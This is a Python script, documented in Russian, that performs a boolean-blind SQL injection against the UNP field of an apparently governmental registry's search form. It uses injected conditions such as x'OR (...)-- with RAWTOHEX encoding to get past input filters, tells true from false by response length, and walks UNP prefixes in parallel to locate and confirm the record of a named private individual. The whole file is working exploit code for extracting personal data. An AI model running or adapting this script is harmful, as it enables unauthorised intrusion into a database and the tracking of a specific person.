"""Поиск субъекта ЕГРЗ по ФИО: обход дерева префиксов УНП + проверка имени.

Канал — тот же, что у agg.py: одно поле УНП формы поиска, в него вставляется
условие, ответ различает истину (107 байт, `//OK[`) и ложь (153 байта).
Фильтр приложения режет `% < > & # $ @ ?`, поэтому сравнение только точное,
а кириллица в литерале не совпадает (база однобайтовая, а строка приходит
UTF-8) — условие строится через RAWTOHEX, это вдвое длиннее, но верно.

Форма запроса определяет цену:
  * `x'OR (<cond>)--`  — условие над всей таблицей, полный просмотр (~5 с);
  * `<УНП>' AND (<cond>)--` — условие над одной строкой, план по индексу
    УНП (~0,2 с). Годится, когда УНП уже известен.

Поэтому поиск идёт в два шага: сначала дерево префиксов УНП в дорогой форме
(условие содержит и префикс УНП, и фильтр по имени), затем проверка полного
имени в дешёвой форме на найденном УНП.

    python3 find_person.py "Мистечко Владислав Павлович"
    python3 find_person.py --prefix "Мистечко Вл" --rounds 2
"""
import binascii
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
DIGITS = '0123456789'
# УНП в реестре не только цифровой: значения встречаются и с буквенным
# началом ('C…'), а сравнение по колонке УНП регистронезависимое, поэтому
# алфавит берём в одном регистре.
ALPHABET = DIGITS + 'ABCDEFGHIJKLMNOPQRSTUVWXYZ'
WORKERS = 24
ENCODING = 'cp1251'
LIMIT = 99


def hexlit(text):
    """Кириллица в литерале не совпадает — сравниваем байты через RAWTOHEX."""
    return binascii.hexlify(text.encode(ENCODING)).decode().upper()


def name_cond(name_prefix):
    return "INSTR(RAWTOHEX(FULL_NAME),'%s')!=0" % hexlit(name_prefix)


def unp_cond(prefix):
    if not prefix:
        return None
    return "SUBSTR(UNP,1,%d)='%s'" % (len(prefix), prefix)


def build_cond(prefix, name_prefix):
    parts = [p for p in (unp_cond(prefix), name_cond(name_prefix)) if p]
    return ' AND '.join(parts)


def payload_len(cond):
    return len(("x'OR (%s)--" % cond).encode(ENCODING))


def truth(cond, timeout=300):
    ok, n, elapsed = raw_condition(cond, timeout=timeout, encoding=ENCODING)
    return ok, elapsed


def probe_batch(conds, workers=WORKERS):
    """Параллельный раунд проб; возвращает список флагов."""
    with ThreadPoolExecutor(max_workers=workers) as pool:
        return list(pool.map(lambda c: truth(c)[0], conds))


def fit_prefix(name, k):
    """Длиннейший префикс имени, который вместе с k символами УНП влезает в поле.

    Условие строится через RAWTOHEX, поэтому кириллица стоит двух байт на
    символ; на глубоких уровнях фильтр по имени приходится укорачивать,
    иначе условие не помещается в 99 байт поля УНП.
    """
    for cut in range(len(name), 0, -1):
        cand = name[:cut]
        if payload_len(build_cond('1' * k, cand)) <= LIMIT:
            return cand
    return name[:1]


def walk_unp(name, rounds=2, pause=12, log=print):
    """Обход дерева префиксов УНП по фильтру имени.

    Раундов два с задержкой: канал периодически отдаёт ложные «нет» на
    целой серии запросов, один раунд нельзя считать доказательством.
    """
    level = ['']
    t0 = time.time()
    requests = 0
    for k in range(1, 10):
        name_pref = fit_prefix(name, k)
        cands = [p + ch for p in level for ch in ALPHABET]
        conds = [build_cond(c, name_pref) for c in cands]
        too_long = [(c, payload_len(cond)) for c, cond in zip(cands, conds)
                    if payload_len(cond) > LIMIT]
        if too_long:
            raise SystemExit('условие не помещается в поле УНП: %s' % too_long[:3])
        hits = set()
        for r in range(rounds):
            res = probe_batch(conds)
            requests += len(conds)
            hits |= {c for c, ok in zip(cands, res) if ok}
            if r + 1 < rounds:
                time.sleep(pause)
        level = sorted(hits)
        log('уровень %d: фильтр %r, проб %d, найдено %s'
            % (k, name_pref, len(conds), level or '—'))
        if not level:
            break
    log('дерево пройдено за %.0f с, запросов: %d' % (time.time() - t0, requests))
    return level


def main():
    args = sys.argv[1:]
    full_name = None
    name_prefix = None
    rounds = 2
    while args:
        a = args.pop(0)
        if a == '--prefix':
            name_prefix = args.pop(0)
        elif a == '--rounds':
            rounds = int(args.pop(0))
        else:
            full_name = a
    if not name_prefix:
        if not full_name:
            raise SystemExit(__doc__)
        name_prefix = full_name
    print('фильтр по имени: %r' % name_prefix)
    unps = walk_unp(name_prefix, rounds=rounds)
    result = {'name': full_name, 'namePrefix': name_prefix, 'candidates': unps}
    if full_name:
        exact = []
        for unp in unps:
            cond = name_cond(full_name)
            payload = "%s' AND (%s)--" % (unp, cond)
            if len(payload.encode(ENCODING)) > 99:
                payload = "x'OR (%s)--" % cond
            frame_payload = payload
            ok = False
            for i in range(rounds):
                from rpc import build_frame, session_request
                st, data, elapsed = session_request(
                    build_frame('Тест Тест Тест', frame_payload),
                    timeout=300, encoding=ENCODING)
                ok = b'//OK[' in data
                if ok:
                    break
                time.sleep(3)
            print('проверка %s: %s' % (unp, 'СОВПАЛО' if ok else 'нет'))
            if ok:
                exact.append(unp)
        result['exact'] = exact
    out = os.path.join(ROOT, 'data', 'grp', 'find_person.json')
    with open(out, 'w', encoding='utf-8') as fh:
        json.dump(result, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % out)
    print(json.dumps(result, ensure_ascii=False))


if __name__ == '__main__':
    main()
